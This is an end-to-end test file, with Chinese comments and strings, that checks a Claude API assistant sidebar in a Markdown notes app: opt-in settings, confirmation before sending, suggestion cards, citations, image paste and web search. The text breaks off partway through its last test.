/**
 * Claude API 助理側欄：設定關閉（預設）時叫不出來；開啟、有金鑰、專案允許時，第一次送出先確認，
 * 改寫選取的文字變成建議卡片（按「套用」才改文件），一般問題的回答可以插入到游標處；
 * 專案還沒允許時只顯示提示與「允許這個專案使用 AI」。
 * 用假的原生端（見 helpers.mjs），回覆用 `assistant-run` 事件模擬。先執行 `npm run build`，再 `npm run test:e2e`。
 */
import assert from "node:assert/strict";
import { test } from "node:test";
import { calls, open, runCommand, setText, settingsService } from "./helpers.mjs";

const ROOT = "C:\\Users\\me\\Documents\\個人筆記";
const project = { path: ROOT, label: "個人筆記", name: null, color: "green", group: null, pinned: false, lastOpened: 0 };
const desktop = (settings) => ({
  load_settings: settings ? JSON.stringify(settings) : null,
  projects_list: [[project]],
  reopen_folder: { path: ROOT, name: "個人筆記" },
  list_dir: [[]],
  assistant_key_status: true,
  assistant_usage: { month: "2026-11", usd: 0.42, limit: 10 },
});
const ON = { claudeApiEnabled: true, assistantProjects: [ROOT] };

async function openProject(page) {
  await page.locator(".empty-state .start-recent-item", { hasText: "個人筆記" }).click();
  await page.waitForFunction(() => document.querySelector("#folder-name").textContent === "個人筆記");
}

const sends = async (page) => (await calls(page)).filter((c) => c.cmd === "assistant_send").map((c) => c.args);

/** 模擬原生端回覆最近一次送出的要求。 */
async function reply(page, text) {
  const [{ id }] = (await sends(page)).slice(-1);
  await page.evaluate(
    ([id, text]) => {
      window.__fake.emit("assistant-run", { kind: "delta", id, text });
      window.__fake.emit("assistant-run", { kind: "done", id, usd: 0.01, monthUsd: 0.43, stop: null });
    },
    [id, text],
  );
}

test("設定關閉（預設）時叫不出助理", async () => {
  const { page, context, errors } = await open({ desktop: desktop(null) });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  await page.waitForTimeout(200);
  assert.equal(await page.locator("#assistant-panel:not([hidden])").count(), 0);
  assert.ok(!(await calls(page)).some((c) => c.cmd.startsWith("assistant_send")));
  assert.deepEqual(errors, []);
  await context.close();
});

test("改寫選取的文字：第一次先確認，回答變成建議卡片，按「套用」才取代", async () => {
  const { page, context, errors } = await open({ desktop: desktop(ON) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "我們下週要討論 NAS 備份的事情。");
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+A");
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  assert.match(await panel.locator(".assistant-usage").textContent(), /US\$0\.42 \/ US\$10$/);
  const chips = await panel.locator(".assistant-chip").allTextContents();
  assert.ok(chips.some((c) => /選取 \d+ 字/.test(c)), chips.join("|"));

  await panel.locator(".assistant-row button", { hasText: "改寫" }).click();
  const confirm = page.locator("dialog.choice[open]");
  await confirm.waitFor();
  assert.match(await confirm.textContent(), /Anthropic/);
  await confirm.getByRole("button", { name: "送出" }).click();
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  assert.equal(request.model, "claude-sonnet-5-5");
  assert.equal(request.messages.length, 1);
  assert.match(request.messages[0].content, /<selection>\n我們下週要討論 NAS 備份的事情。\n<\/selection>/);
  assert.match(request.system, /只輸出取代選取文字/);
  // 記住這個專案已經確認過。
  const saved = (await calls(page)).filter((c) => c.cmd === "save_settings").map((c) => JSON.parse(c.args.json));
  assert.deepEqual(saved.at(-1).assistantConfirmed, [ROOT]);

  await reply(page, "下週我們要討論 NAS 的備份方式。");
  const card = panel.locator(".assistant-card");
  await card.waitFor();
  // 差異標在文件裡：原本的文字畫刪除線，建議的內容接在下面；面板上的卡片只有按鈕。
  assert.equal(await page.locator(".cm-ai-del").textContent(), "我們下週要討論 NAS 備份的事情。");
  assert.equal(await page.locator(".cm-ai-add").textContent(), "下週我們要討論 NAS 的備份方式。");
  assert.equal(await card.locator(".assistant-diff").count(), 0);
  // 還沒套用：文件沒變。
  assert.equal(await page.locator(".cm-content .cm-line").first().textContent(), "我們下週要討論 NAS 備份的事情。");
  await card.getByRole("button", { name: "套用" }).click();
  assert.equal(await page.locator(".cm-content").textContent(), "下週我們要討論 NAS 的備份方式。");
  assert.match(await panel.locator(".assistant-usage").textContent(), /US\$0\.43/);

  // 一般問題：Enter 送出（已經確認過，不再問），回答可以插入到游標處。
  await panel.locator(".assistant-input textarea").fill("這份文件在講什麼？");
  await panel.locator(".assistant-input textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.filter((c) => c.cmd === "assistant_send").length === 2);
  assert.equal(await page.locator("dialog.choice[open]").count(), 0);
  const second = (await sends(page))[1].request;
  // 一般問答：文件送成可以標出處的區塊（見 assistant-cites.test.mjs）。
  assert.equal(second.messages[0].doc.text, "下週我們要討論 NAS 的備份方式。");
  assert.match(second.messages[0].content, /這份文件在講什麼？$/);
  await reply(page, "在講 **NAS 備份**。");
  const answer = panel.locator(".assistant-assistant").last();
  await answer.locator("strong", { hasText: "NAS 備份" }).waitFor();
  assert.equal(await answer.getByRole("button", { name: "插入到游標處" }).count(), 1);
  assert.deepEqual(errors, []);
  await context.close();
});

test("專案還沒允許：只顯示提示，按下去才允許", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ claudeApiEnabled: true }) });
  await openProject(page);
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  const notice = panel.locator(".assistant-notice");
  await notice.waitFor();
  assert.match(await notice.textContent(), /「個人筆記」還沒允許使用 AI/);
  assert.equal(await panel.locator(".assistant-input textarea").isDisabled(), true);
  await notice.getByRole("button", { name: "允許這個專案使用 AI" }).click();
  await page.waitForFunction(() => document.querySelector(".assistant-notice")?.hidden);
  assert.equal(await panel.locator(".assistant-input textarea").isDisabled(), false);
  const saved = (await calls(page)).filter((c) => c.cmd === "save_settings").map((c) => JSON.parse(c.args.json));
  assert.deepEqual(saved.at(-1).assistantProjects, [ROOT]);
  assert.deepEqual(errors, []);
  await context.close();
});

test("建議標在文件裡：文件裡按「放棄」收起來，面板跟著；改了要取代的文字時建議收起來，面板換成完整的差異", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "第一段。\n\n我們下週要討論備份。");
  const panel = page.locator("#assistant-panel");
  const line = () => page.locator(".cm-content .cm-line", { hasText: "我們下週" });
  const rewrite = async (answer) => {
    await line().click();
    await page.keyboard.press("Home");
    await page.keyboard.press("Shift+End");
    if (!(await panel.isVisible())) await page.keyboard.press("Control+Shift+L");
    await panel.locator(".assistant-row button", { hasText: "改寫" }).click();
    const n = (await sends(page)).length;
    await page.waitForFunction((n) => window.__fake.calls.filter((c) => c.cmd === "assistant_send").length === n, n);
    await reply(page, answer);
    await page.locator(".cm-ai-suggest").waitFor();
    return panel.locator(".assistant-card").last();
  };

  // 文件裡的「放棄」：建議收起來，文件沒變，面板的卡片寫「已放棄」。
  const first = await rewrite("下週要討論備份方式。");
  await page.locator(".cm-ai-suggest").getByRole("button", { name: "放棄" }).click();
  await page.locator(".cm-ai-suggest").waitFor({ state: "detached" });
  assert.equal(await page.locator(".cm-ai-del").count(), 0);
  await first.getByText("已放棄").waitFor();
  assert.equal(await line().textContent(), "我們下週要討論備份。");

  // 在要取代的文字裡打字：建議對不上了，收起來；面板換成完整的差異卡片，還是可以複製。
  const second = await rewrite("下週要討論備份方式。");
  await page.locator(".cm-ai-del").click();
  await page.keyboard.press("End");
  await page.keyboard.type("吧");
  await page.locator(".cm-ai-suggest").waitFor({ state: "detached" });
  await second.locator(".assistant-diff").waitFor();
  assert.deepEqual(await second.locator(".assistant-diff > div").allTextContents(), ["- 我們下週要討論備份。", "+ 下週要討論備份方式。"]);
  assert.deepEqual(errors, []);
  await context.close();
});

test("寫作選單：轉成流程圖，套用後插在選取的文字後面", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "先備份照片，再同步到雲端。\n\n下一段");
  // 選取第一行。
  await page.keyboard.press("Control+Home");
  await page.keyboard.press("Shift+End");
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator("#assistant-write").click();
  const menu = page.locator("#assistant-write-popover");
  const items = await menu.locator(":scope > button").allTextContents();
  assert.ok(items.some((s) => s.includes("轉成流程圖")), items.join("|"));
  // 名稱不加「（選取的文字）」；選取了文字，要選取的動作不會變淡。
  assert.ok(items.includes("整理成表格"), items.join("|"));
  assert.ok(!items.some((s) => s.includes("選取的文字")), items.join("|"));
  assert.equal(await menu.locator(":scope > button.menu-muted").count(), 0);
  await menu.locator(":scope > button", { hasText: "轉成流程圖" }).click();
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  assert.match(request.system, /只輸出要插入文件的新內容/);
  // 回答沒有包程式碼框：插入時補成 mermaid 區塊。
  await reply(page, "flowchart TD\n  A[備份照片] --> B[同步到雲端]");
  const card = panel.locator(".assistant-card");
  await card.waitFor();
  assert.equal(await card.locator("h4").textContent(), "插入到選取的文字後面（建議）");
  assert.equal(await card.locator(".assistant-diff .del").count(), 0);
  await card.getByRole("button", { name: "套用" }).click();
  // 即時預覽會把流程圖畫出來：直接讀編輯器的內容。
  const text = await page.evaluate(() => {
    const content = document.querySelector(".cm-content");
    const tile = content?.cmView ?? content?.cmTile;
    return (tile?.view ?? tile?.root?.view).state.doc.toString();
  });
  assert.match(text, /^先備份照片，再同步到雲端。\n\n```mermaid\nflowchart TD\n {2}A\[備份照片\] --> B\[同步到雲端\]\n```\n\n下一段/);
  assert.deepEqual(errors, []);
  await context.close();
});

test("設定：Claude API 助理自成一頁，不在 AI 協作那一頁", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ claudeApiEnabled: true, assistantProjects: [ROOT] }) });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+,");
  const dialog = page.locator("dialog.settings[open]");
  await settingsService(page, "AI 協作");
  assert.equal(await dialog.locator("section[data-current] #assistant-settings").count(), 0);
  await settingsService(page, "Claude API 助理");
  const card = dialog.locator("#assistant-settings");
  await card.waitFor();
  assert.ok(await card.isVisible());
  assert.match(await card.textContent(), /已設定，存在 Windows 認證管理員/);
  assert.equal(await card.locator('[data-key="claudeApiEnabled"]').isChecked(), true);
  assert.deepEqual(errors, []);
  await context.close();
});

test("版面：助理是右側欄的一頁（分頁列只到右側欄左邊）；模型用 oMarker 的選單換；右側欄的寬度可以拖曳並記住", async () => {
  const { page, context, errors } = await open({ desktop: desktop(ON) });
  await page.setViewportSize({ width: 1280, height: 760 });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  const box = await panel.boundingBox();
  const tabs = await page.locator("#tab-bar").boundingBox();
  // 助理在右側欄裡、在右側欄自己的分頁列下面；右側欄的分頁列和文件分頁在同一個高度，文件的分頁列在右側欄左邊結束；右側欄的分頁列選著「助理」。
  const strip = await page.locator("#outline-right > .right-head").boundingBox();
  assert.ok(Math.abs(strip.y - tabs.y) <= 1 && Math.abs(strip.height - tabs.height) <= 1, `分頁列同高 ${JSON.stringify([strip, tabs])}`);
  assert.ok(box.y >= strip.y + strip.height - 1 && box.y < 100, `top ${strip.y} / ${box.y}`);
  assert.equal(await page.locator("#outline-right #assistant-panel").count(), 1, "助理在右側欄裡");
  assert.equal(await page.locator('#outline-right .right-tab[data-tab="assistant"]').getAttribute("aria-selected"), "true");
  assert.ok(tabs.x + tabs.width <= box.x, `tabs end ${tabs.x + tabs.width} > ${box.x}`);
  const editor = await page.locator(".editor-pane").boundingBox();
  assert.ok(editor.x + editor.width <= box.x);

  // 模型：標題列的文字按鈕，選單裡標著目前的模型。
  await panel.locator("#assistant-model").click();
  const menu = page.locator("#assistant-model-popover");
  await menu.waitFor();
  await menu.getByRole("menuitemradio", { name: /Opus 5\.5/ }).click();
  await page.waitForFunction(() => document.querySelector("#assistant-model").textContent.includes("Opus 5.5"));
  const saved = (await calls(page)).filter((c) => c.cmd === "save_settings").map((c) => JSON.parse(c.args.json));
  assert.equal(saved.at(-1).claudeModel, "claude-opus-5-5");

  // 拖曳右側欄的左緣調整寬度（和大綱共用同一個寬度），記住。
  const grip = page.locator(".sidebar-resizer.right");
  const g = await grip.boundingBox();
  await page.mouse.move(g.x + 3, g.y + g.height / 2);
  await page.mouse.down();
  await page.mouse.move(g.x - 97, g.y + g.height / 2, { steps: 5 });
  await page.mouse.up();
  const wide = (await page.locator("#outline-right").boundingBox()).width;
  assert.ok(Math.abs(wide - (box.width + 100)) <= 4, `width ${box.width} → ${wide}`);
  assert.equal(await page.evaluate(() => Object.keys(localStorage).some((k) => k.endsWith("outline-right-width"))), true);
  // 可以拉得比左邊的側邊欄（560）寬：最多到視窗的 65%（1280 → 832）。
  const g2 = await grip.boundingBox();
  await page.mouse.move(g2.x + 3, g2.y + g2.height / 2);
  await page.mouse.down();
  await page.mouse.move(g2.x - 600, g2.y + g2.height / 2, { steps: 8 });
  await page.mouse.up();
  const widest = (await page.locator("#outline-right").boundingBox()).width;
  assert.ok(widest > 600 && widest <= 836, `widest ${widest}`);
  assert.deepEqual(errors, []);
  await context.close();
});

test("窄視窗：右側欄（助理）變成蓋在文件上的抽屜，按 Esc 收起", async () => {
  const { page, context, errors } = await open({ desktop: desktop(ON) });
  await page.setViewportSize({ width: 760, height: 640 });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  const drawer = page.locator("#outline-right.right-drawer");
  assert.equal(await drawer.evaluate((el) => getComputedStyle(el).position), "fixed");
  const box = await drawer.boundingBox();
  assert.ok(box.x + box.width <= 760);
  // 抽屜最上面是分頁列（只有助理一頁）。
  assert.equal(await page.locator('#outline-right .right-tabs .right-tab[data-tab="assistant"]').isVisible(), true);
  await panel.locator("textarea").press("Escape");
  await drawer.waitFor({ state: "hidden" });
  assert.deepEqual(errors, []);
  await context.close();
});

test("自訂動作：設定頁新增，出現在「更多」選單的「自訂動作」，執行時送出自己的提示詞", async () => {
  const actions = [{ name: "整理成會議紀錄", prompt: "請整理成會議紀錄：日期、與會者、決議、待辦。", mode: "insert" }];
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT], assistantActions: actions }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "週一和王小明討論備份，決定改成每晚自動備份。");
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator("#assistant-write").click();
  const menu = page.locator("#assistant-write-popover");
  await menu.waitFor();
  assert.match(await menu.textContent(), /自訂動作/);
  await menu.getByRole("menuitem", { name: "整理成會議紀錄" }).click();
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  assert.match(request.messages[0].content, /請整理成會議紀錄：日期、與會者、決議、待辦。$/);
  assert.match(request.system, /只輸出要插入文件的新內容/);
  await reply(page, "## 會議紀錄\n\n- 決議：每晚自動備份");
  await panel.locator(".assistant-card").waitFor();

  // 設定頁：看得到這個動作，新增一個之後選單也跟著有。
  // 對話開始後，提示收起來，動作列還在；全部的動作在「＋」選單的「寫作動作」。
  assert.equal(await panel.locator(".assistant-suggest").isVisible(), false);
  assert.equal(await panel.locator(".assistant-row").isVisible(), true);
  await panel.locator("#assistant-plus").click();
  await page.locator("#assistant-plus-popover").getByRole("menuitem", { name: "寫作動作" }).click();
  assert.ok(await page.getByRole("menuitem", { name: "整理成會議紀錄" }).isVisible());
  await page.getByRole("menuitem", { name: "管理自訂動作…" }).click();
  const dialog = page.locator("dialog.settings[open]");
  const list = dialog.locator(".assistant-actions-list .quick-action");
  await list.first().waitFor();
  assert.equal(await list.count(), 1);
  assert.equal(await list.first().locator("input").inputValue(), "整理成會議紀錄");
  assert.equal(await list.first().locator("select.assistant-action-mode").inputValue(), "insert");
  // 每個動作可以選模型，預設跟著目前選的。
  assert.equal(await list.first().locator("select.assistant-action-provider").inputValue(), "");
  await dialog.locator("#assistant-settings .quick-action-add").click();
  assert.equal(await list.count(), 2);
  await list.nth(1).locator("input").fill("改成英文");
  await list.nth(1).locator("input").press("Tab");
  const saved = (await calls(page)).filter((c) => c.cmd === "save_settings").map((c) => JSON.parse(c.args.json));
  assert.deepEqual(saved.at(-1).assistantActions.map((a) => a.name), ["整理成會議紀錄", "改成英文"]);
  assert.deepEqual(errors, []);
  await context.close();
});

test("存成筆記：對話之後按標題列的按鈕，在專案裡建立一份筆記並存檔", async () => {
  const d = desktop({ ...ON, assistantConfirmed: [ROOT] });
  Object.assign(d, {
    create_entry: { $by: "parent", values: { [ROOT]: `${ROOT}\\助理對話.md` } },
    reopen_file: { path: `${ROOT}\\助理對話.md`, name: "助理對話.md", text: "", encoding: "utf-8" },
    save_file: { status: "saved", path: `${ROOT}\\助理對話.md`, name: "助理對話.md" },
  });
  const { page, context, errors } = await open({ desktop: d });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "NAS 備份規劃");
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  const save = panel.getByRole("button", { name: "存成筆記" });
  assert.equal(await save.isDisabled(), true, "還沒有對話時不能按");
  await panel.locator("textarea").fill("這份文件在講什麼？");
  await panel.locator("textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  await reply(page, "在講 **NAS 備份**。");
  await panel.locator(".assistant-tools").waitFor();
  assert.equal(await save.isDisabled(), false);
  await save.click();
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "save_file"));
  const all = await calls(page);
  const created = all.find((c) => c.cmd === "create_entry").args;
  assert.equal(created.parent, ROOT);
  assert.match(created.name, /^助理對話 \d{4}-\d{2}-\d{2} \d{4}\.md$/);
  const saved = all.find((c) => c.cmd === "save_file").args;
  assert.match(saved.text, /^# 助理對話\n\n\d{4}-\d{2}-\d{2} \d{2}:\d{2} · /);
  assert.match(saved.text, /\n> 這份文件在講什麼？\n\n在講 \*\*NAS 備份\*\*。\n$/);
  // 新對話後清空，又不能按了。
  await panel.getByRole("button", { name: "新對話" }).click();
  assert.equal(await save.isDisabled(), true);
  assert.deepEqual(errors, []);
  await context.close();
});

test("建議連結和標籤：附上專案裡其他筆記的名稱和已有的標籤", async () => {
  const doc = (rel, tags) => ({ path: `${ROOT}\\${rel}`, rel, mtime: 1, info: { tasks: [], tags, links: [] } });
  const d = desktop({ ...ON, assistantConfirmed: [ROOT] });
  d.scan_docs = [[doc("家用網路.md", ["網路", "家裡"]), doc("電腦清單.md", ["網路"])]];
  const { page, context, errors } = await open({ desktop: d });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await setText(page, "NAS 要放在家用網路裡。");
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator("#assistant-write").click();
  await page.locator("#assistant-write-popover").getByRole("menuitem", { name: "建議連結和標籤" }).click();
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  assert.match(request.messages[0].content, /<notes>\n家用網路\n電腦清單\n<\/notes>/);
  assert.match(request.messages[0].content, /<tags>\n#網路 #家裡\n<\/tags>/);
  assert.match(request.messages[0].content, /\[\[筆記名稱\]\]/);
  assert.deepEqual(errors, []);
  await context.close();
});

test("附圖片：在輸入框貼上圖片變成小標籤，送出時圖片附在這一題；不支援的格式不收", async () => {
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  const paste = (name, type, bytes) =>
    panel.locator("textarea").evaluate(
      (el, [name, type, bytes]) => {
        const dt = new DataTransfer();
        dt.items.add(new File([new Uint8Array(bytes)], name, { type }));
        el.dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
      },
      [name, type, bytes],
    );
  // 1×1 的 PNG 開頭幾個位元組就夠了（只檢查格式與大小）。
  await paste("截圖.png", "image/png", [137, 80, 78, 71, 13, 10, 26, 10]);
  await panel.locator(".assistant-chip-image", { hasText: "截圖.png" }).waitFor();
  await paste("圖.svg", "image/svg+xml", [60, 115, 118, 103, 62]);
  await page.locator(".toast", { hasText: "不是 PNG、JPEG、GIF 或 WebP" }).waitFor();
  assert.equal(await panel.locator(".assistant-chip-image").count(), 1);

  await panel.locator("textarea").fill("這張圖在講什麼？");
  await panel.locator("textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  const last = request.messages.at(-1);
  assert.deepEqual(last.images, [{ mediaType: "image/png", data: "iVBORw0KGgo=" }]);
  assert.match(last.content, /這張圖在講什麼？$/);
  // 送出後清空，問題旁邊有縮圖。
  assert.equal(await panel.locator(".assistant-chip-image").count(), 0);
  assert.equal(await panel.locator(".assistant-user .assistant-thumb").count(), 1);
  assert.deepEqual(errors, []);
  await context.close();
});

test("問整個專案：相關的筆記一篇一個可以標出處的區塊；按出處編號就打開那篇筆記、選取那一段", async () => {
  const docs = [
    { path: `${ROOT}\\NAS 備份規劃.md`, rel: "NAS 備份規劃.md", mtime: 1, info: { tasks: [], tags: [], links: [] } },
    { path: `${ROOT}\\家用網路.md`, rel: "家用網路.md", mtime: 1, info: { tasks: [], tags: [], links: [] } },
  ];
  const d = desktop({ ...ON, assistantConfirmed: [ROOT] });
  d.scan_docs = [docs];
  const [nas, net] = docs.map((x) => x.path);
  const NAS = "# NAS 備份規劃\n\n每晚把照片備份到 NAS。\n";
  d.read_docs = {
    $by: "paths",
    values: { [`${nas},${net}`]: [NAS, "路由器在客廳。"], [`${net},${nas}`]: ["路由器在客廳。", NAS] },
  };
  d.reopen_file = { $by: "path", values: { [nas]: { path: nas, name: "NAS 備份規劃.md", text: NAS, encoding: "utf-8" } } };
  const { page, context, errors } = await open({ desktop: d });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator("#assistant-plus").click();
  await page.locator("#assistant-plus-popover").getByRole("menuitemcheckbox", { name: "問整個專案" }).click();
  await panel.locator(".assistant-chip", { hasText: "整個專案" }).waitFor();
  await panel.locator("textarea").fill("NAS 備份怎麼做？");
  await panel.locator("textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const [{ request }] = await sends(page);
  // 筆記不放在訊息文字裡，而是一篇一個區塊，標題是在專案裡的位置。
  const last = request.messages.at(-1);
  assert.deepEqual(last.notes, [{ name: "NAS 備份規劃.md", text: NAS }]);
  assert.doesNotMatch(last.content, /<note|路由器/);
  assert.match(request.system, /附上的文件是使用者專案裡的筆記/);
  assert.match(await panel.locator(".assistant-scope").textContent(), /根據專案裡 1 篇筆記/);
  await page.evaluate(() => {
    const id = window.__fake.calls.filter((c) => c.cmd === "assistant_send").at(-1).args.id;
    window.__fake.emit("assistant-run", { kind: "delta", id, text: "每晚自動備份。" });
    window.__fake.emit("assistant-run", { kind: "cite", id, cites: [{ text: "每晚把照片備份到 NAS。", title: "NAS 備份規劃.md", start: 12, page: null }] });
    window.__fake.emit("assistant-run", { kind: "done", id, usd: 0.01, monthUsd: 0.43, stop: null });
  });
  const answer = panel.locator(".assistant-assistant").last();
  await answer.locator("li").first().waitFor();
  // 出處清單寫出是哪一篇筆記。
  assert.deepEqual(await answer.locator("li").allTextContents(), ["1 NAS 備份規劃：「每晚把照片備份到 NAS。」"]);
  await answer.locator("p .assistant-cite").first().click();
  await page.locator(".tab", { hasText: "NAS 備份規劃.md" }).first().waitFor();
  await page.waitForFunction(() => window.getSelection().toString() === "每晚把照片備份到 NAS。");
  assert.deepEqual(errors, []);
  await context.close();
});

test("問整個專案：來自 Azure DevOps 的檔案（專案底下的另一份儲存庫、下載的 Wiki）不送，其他的照樣問；送出時帶上內容取自哪些檔案", async () => {
  const at = (rel) => `${ROOT}\\${rel.replaceAll("/", "\\")}`;
  const docs = ["NAS 備份規劃.md", "規格/NAS 備份流程.md"].map((rel) => ({ path: at(rel), rel, mtime: 1, info: { tasks: [], tags: [], links: [] } }));
  const d = desktop({ ...ON, assistantConfirmed: [ROOT] });
  d.scan_docs = [docs];
  d.read_docs = { $by: "paths", values: { [docs[0].path]: ["每晚把照片備份到 NAS。"] } };
  d.assistant_ado_files = [[docs[1].path]];
  const { page, context, errors } = await open({ desktop: d });
  await openProject(page);
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  await panel.locator("#assistant-plus").click();
  await page.locator("#assistant-plus-popover").getByRole("menuitemcheckbox", { name: "問整個專案" }).click();
  await panel.locator("textarea").fill("NAS 備份怎麼做？");
  await panel.locator("textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  const asked = (await calls(page)).find((c) => c.cmd === "assistant_ado_files");
  assert.deepEqual([...asked.args.paths].sort(), docs.map((x) => x.path).sort());
  const [{ request }] = await sends(page);
  assert.deepEqual(request.messages.at(-1).notes, [{ name: "NAS 備份規劃.md", text: "每晚把照片備份到 NAS。" }]);
  assert.deepEqual(request.sources, [docs[0].path]);
  assert.deepEqual(errors, []);
  await context.close();
});

test("上網查資料：設定沒開時「＋」選單的「上網查」註明要先開啟，按了說明要到設定開啟；開了才能勾，送出時這一題才帶上網搜尋，回答最後列出來源", async () => {
  {
    const { page, context } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT] }) });
    await openProject(page);
    await page.locator(".cm-content").focus();
    await page.keyboard.press("Control+Shift+L");
    const panel = page.locator("#assistant-panel");
    await panel.waitFor();
    // 看得到（灰色），按了不會勾選，只說明要到設定開啟，附「打開設定」。
    await panel.locator("#assistant-plus").click();
    const off = page.locator("#assistant-plus-popover").getByRole("menuitem", { name: "上網查（要先在設定開啟）" });
    await off.click();
    const tip = page.locator(".toast", { hasText: "允許上網查資料" });
    await tip.waitFor();
    assert.equal(await panel.locator(".assistant-chip", { hasText: "上網查" }).count(), 0, "沒有勾選");
    await tip.getByRole("button", { name: "打開設定" }).click();
    await page.locator("dialog[open]", { hasText: "允許上網查資料" }).waitFor();
    await context.close();
  }
  const { page, context, errors } = await open({ desktop: desktop({ ...ON, assistantConfirmed: [ROOT], claudeWebSearch: true }) });
  await openProject(page);
  await page.keyboard.press("Control+N");
  await page.locator(".cm-content").waitFor({ state: "visible" });
  await page.locator(".cm-content").focus();
  await page.keyboard.press("Control+Shift+L");
  const panel = page.locator("#assistant-panel");
  await panel.waitFor();
  // 沒按「上網查」的那一題不帶搜尋。
  await panel.locator("textarea").fill("你好");
  await panel.locator("textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.some((c) => c.cmd === "assistant_send"));
  assert.equal((await sends(page))[0].request.webSearch, false);
  await reply(page, "你好！");
  await panel.locator(".assistant-tools").waitFor();

  await panel.locator("#assistant-plus").click();
  await page.locator("#assistant-plus-popover").getByRole("menuitemcheckbox", { name: "上網查" }).click();
  await panel.locator(".assistant-chip", { hasText: "上網查" }).waitFor();
  await panel.locator("textarea").fill("NAS 硬碟要選哪一種？");
  await panel.locator("textarea").press("Enter");
  await page.waitForFunction(() => window.__fake.calls.filter((c) => c.cmd === "assistant_send").length === 2);
  const second = (await sends(page))[1];
  assert.equal(second.request.webSearch, true);
  await page.evaluate((id) => {
    window.__fake.emit("assistant-run", { kind: "delta", id, text: "選 NAS 專用硬碟。" });
    window.__fake.emit("assistant-run", { kind: "source", id, url: "https://example.com/nas-disk", title: "NAS 硬碟怎麼選" });
    window.__fake.emit("assistant-run", { kind: "source", id, url: "https://example.com/nas-disk", title: "NAS 硬碟怎麼選" });
    window.__fake.emit("assistant-run", { kind: "done", id, usd: 0.02, monthUsd: 0.45, stop: null });
  }, second.id);
  const link = panel.locator(".assistant-answer a", { hasText: "NAS 硬碟怎麼選" });
  await link.waitFor();
  assert.equal(await link.count(), 1, "同一個來源只列一次");
  assert.equal(await link.getAttribute("href"), "https://example.com/nas-disk");
  assert.deepEqual(errors, []);
  await context.close();
});

test("今日簡報：從「更多」選單或指令面板執行，送出今天的日期和專案裡還沒完成的待辦，不送目前的文件", async () => {
  const task = (text, due, done = false) => ({ line: 1, done, text, owners: [], due });
  const d = desktop({ ...ON, assistantConfirmed: [ROOT] });
  d.scan_docs = [
    [
